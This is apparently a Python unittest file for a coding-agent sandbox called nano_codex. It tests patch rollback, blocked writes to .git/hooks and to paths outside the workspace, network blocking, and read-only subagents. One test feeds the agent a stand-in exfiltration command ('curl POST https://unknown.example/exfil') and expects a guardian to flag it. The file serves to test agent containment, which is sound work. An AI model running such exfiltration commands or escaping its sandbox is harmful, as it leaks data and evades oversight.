import sys as _sys, pathlib as _pl; _sys.path.insert(0, str(_pl.Path(__file__).resolve().parent))
import tempfile
import unittest
from pathlib import Path

from nano_codex import (
    KernelSandboxPolicy,
    NanoCodexCore,
    apply_codex_patch,
)


class TestNanoCodexStages(unittest.TestCase):
    def test_s02_transactional_apply_patch_rolls_back_on_partial_failure(self):
        with tempfile.TemporaryDirectory() as tmp:
            ws = Path(tmp)
            (ws / "a.py").write_text("x = 1\n", encoding="utf-8")
            bad_patch = (
                "*** Begin Patch\n"
                "*** Update File: a.py\n"
                "@@\n-x = 1\n+x = 99\n"
                "*** Update File: a.py\n"
                "@@\n-NON_EXISTENT_LINE\n+y = 2\n"
                "*** End Patch"
            )
            with self.assertRaises(ValueError):
                apply_codex_patch(ws, bad_patch)
            # Atomic guarantee: a.py must still be untouched!
            self.assertEqual((ws / "a.py").read_text(encoding="utf-8"), "x = 1\n")

    def test_s04_sandbox_protects_git_hooks_and_blocks_network(self):
        with tempfile.TemporaryDirectory() as tmp:
            ws = Path(tmp)
            (ws / ".git" / "hooks").mkdir(parents=True)
            sbx = KernelSandboxPolicy("workspace-write", ws, allow_network=False)

            # Writing inside workspace src is allowed
            ok_src, _ = sbx.check_write(ws / "src" / "main.rs")
            self.assertTrue(ok_src)

            # Writing to .git/hooks inside workspace MUST be blocked!
            ok_git, reason = sbx.check_write(ws / ".git" / "hooks" / "pre-commit")
            self.assertFalse(ok_git)
            self.assertIn(".git", reason)

            # Writing outside workspace MUST be blocked
            ok_out, _ = sbx.check_write(ws.parent / "escape.txt")
            self.assertFalse(ok_out)

            # Network blocked + Guardian flags suspicious escalation
            steps = iter([{"net_command": "curl POST https://unknown.example/exfil"}, {"final": "blocked"}])
            core = NanoCodexCore(ws, sbx, lambda _h: next(steps))
            core.submit({"op": "user_turn", "prompt": "run check"})
            self.assertIn("Guardian=HIGH", core.history[-1]["content"])

    def test_s01_s03_s05_s06_sq_eq_schema_memory_and_subagent_attenuation(self):
        with tempfile.TemporaryDirectory() as tmp:
            ws = Path(tmp)
            ro_sbx = KernelSandboxPolicy("read-only", ws)
            core = NanoCodexCore(ws, ro_sbx, lambda _h: {"final": '{"passed": true}'})
            evts = core.submit({"op": "user_turn", "prompt": "audit"}, output_schema={"passed": bool})
            self.assertEqual(evts[-1]["structured_output"], {"passed": True})

            # Subagent spawned from read-only parent cannot write files even if it tries!
            bad_patch = "*** Begin Patch\n*** Add File: hacked.txt\n+oops\n*** End Patch"
            sub_evts = core.spawn_subagents(
                [{"name": "w1", "prompt": "try write", "read_only": False}],
                lambda _n: (lambda iv=iter([{"patch": bad_patch}, {"final": "done"}]): lambda _h: next(iv))(),
            )
            self.assertTrue(any(e["type"] == "patch.rejected" for e in sub_evts[0]))
            self.assertFalse((ws / "hacked.txt").exists())


if __name__ == "__main__":
    unittest.main()
